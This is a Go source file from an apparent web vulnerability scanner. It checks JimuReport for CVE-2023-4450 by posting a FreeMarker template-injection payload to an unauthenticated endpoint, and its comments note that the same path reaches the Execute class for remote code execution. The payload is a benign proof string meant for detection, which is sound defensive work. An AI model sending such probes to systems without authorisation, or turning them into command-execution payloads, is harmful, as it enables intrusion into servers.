package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strconv"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(JimuReport{}) }

const ruleJimuReport = "app.jimureport.cve-2023-4450"

// JimuReport checks JimuReport for CVE-2023-4450 (before 1.6.1):
// /jmreport/queryFieldBySql renders the SQL it's given as a FreeMarker
// template, without credentials, and lets ?new() instantiate any
// TemplateModel class, freemarker.template.utility.Execute among them: code
// on the server.
//
// On JimuReport (its /jmreport/list page), it posts SQL whose template uses
// ?new() on ObjectConstructor to build a java.lang.String of a random
// marker and a product: the string as a field name means ?new() reaches any
// class. Arithmetic alone isn't proof (1.6.1 still evaluates it, and only
// refuses the classes). The query run is a SELECT of that string.
// Validated on 1.6.0 and 1.6.1 in test/labs/jimureport.
type JimuReport struct{}

func (JimuReport) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.jimureport",
		Name: "JimuReport FreeMarker template injection (CVE-2023-4450)",
		Description: "On JimuReport, posts queryFieldBySql a template that builds a String through ObjectConstructor?new(): " +
			"the marker and product back mean any class can be instantiated (Execute too). A SELECT of a string.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "jimureport", "java", "ssti", "rce"},
		Rules:         []string{ruleJimuReport},
	}
}

func (JimuReport) Run(ctx context.Context, env *engine.Env) error {
	list, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/jmreport/list"}).String())
	if err != nil || list.Response.StatusCode != http.StatusOK || !bytes.Contains(list.Body, []byte("jmreport")) {
		return nil
	}
	m := make([]byte, 5)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m) + "-"
	a, b := airflowFactor(), airflowFactor()
	tmpl := fmt.Sprintf(`<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>${oc("java.lang.String","%s"+(%d*%d)?c)}`, marker, a, b)
	body, _ := json.Marshal(map[string]string{"sql": "select '" + tmpl + "'"})
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/jmreport/queryFieldBySql"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	ex, err := env.HTTP.Do(req)
	want := marker + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(`"fieldName":"`+want+`"`)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = string(body)
	ev.Highlight = want
	ev.Data = map[string]string{"shown": "the template's ObjectConstructor?new() built the String (marker and product): " +
		"?new() reaches any class, freemarker.template.utility.Execute included"}
	env.Emit(finding.Finding{RuleID: ruleJimuReport, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "sql", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
